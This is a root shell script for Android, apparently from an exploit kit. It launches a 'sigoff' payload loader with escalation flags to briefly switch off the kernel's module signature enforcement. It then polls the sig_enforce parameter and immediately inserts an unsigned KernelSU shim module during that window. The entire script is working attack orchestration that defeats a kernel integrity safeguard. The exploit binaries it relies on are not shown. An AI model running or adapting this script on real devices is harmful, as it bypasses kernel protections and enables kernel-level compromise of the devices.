#!/system/bin/sh
# Atomic sigoff -> insmod window. Runs as root - either under `su` (--full-bakasu)
# or directly on the @dfks init-domain root channel (--no-magisk).
#
# The kernel resets sig_enforce to Y within seconds, so the module must be
# inserted in the same instant sig reads N. Start the sigoff payload in the
# background with stdout redirected to a file (a pipe wedges the loader),
# then tight-poll sig_enforce and insmod immediately on N.
set -u
# $1 = absolute workdir holding the staged artifacts. Default keeps the
# original hardcoded path so the magisk/su path is unchanged.
WD=${1:-/data/local/tmp/dco-exploit}
cd "$WD" || exit 1

echo "[bakasu_insmod] boot=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"
echo "[bakasu_insmod] enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"

# Already loaded: idempotent no-op.
if grep -qi kernelsu /proc/modules 2>/dev/null; then
    echo "[bakasu_insmod] kernelsu already loaded, skip"
    grep -i kernelsu /proc/modules
    exit 0
fi

# Verify embedded artifacts are present.
for f in gl_preload.so libksud.so kernelsu_shim_v3.ko; do
    [ -f "$f" ] || { echo "[bakasu_insmod] missing $f"; exit 2; }
done

# Fire sigoff in the background; file redirection keeps the loader from
# wedging, and we do not wait for it to exit before insmod.
rm -f .log_bakasu_sigoff
timeout 400 env LIO_KR_ESCALATE=1 LIO_USE_PAYLOAD_LOCK=1 LIO_KR_FORK_WRITE=1 \
    LIO_KR_FORK_ATTEMPTS=1 LIO_KR_PSELECT_MS=100 LIO_KS_COLLISIONS=6 \
    LIO_SIGOFF=1 ./loader ./gl_preload.so > .log_bakasu_sigoff 2>&1 &
LOADER_PID=$!

# Tight poll: insmod on the first N, before the reset.
S=Y
i=0
while [ "$i" -lt 6000 ]; do
    S=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null | tr -d '\n')
    if [ "$S" = "N" ]; then
        echo "[bakasu_insmod] SIG=N at poll $i -> IMMEDIATE INSMOD"
        ./libksud.so insmod ./kernelsu_shim_v3.ko 2>&1
        echo "[bakasu_insmod] INSMOD_RC=$?"
        break
    fi
    i=$((i + 1))
    sleep 0.05
done

# Stop the loader if still alive; do not fire the primitive again this boot.
kill "$LOADER_PID" 2>/dev/null

sleep 1
echo "[bakasu_insmod] sig_after=$S"
echo "[bakasu_insmod] modules:"
grep -i kernelsu /proc/modules 2>&1
if grep -qi kernelsu /proc/modules 2>/dev/null; then
    echo "[bakasu_insmod] SUCCESS kernelsu loaded"
    exit 0
fi
echo "[bakasu_insmod] FAIL (last sig=$S); see .log_bakasu_sigoff"
exit 1
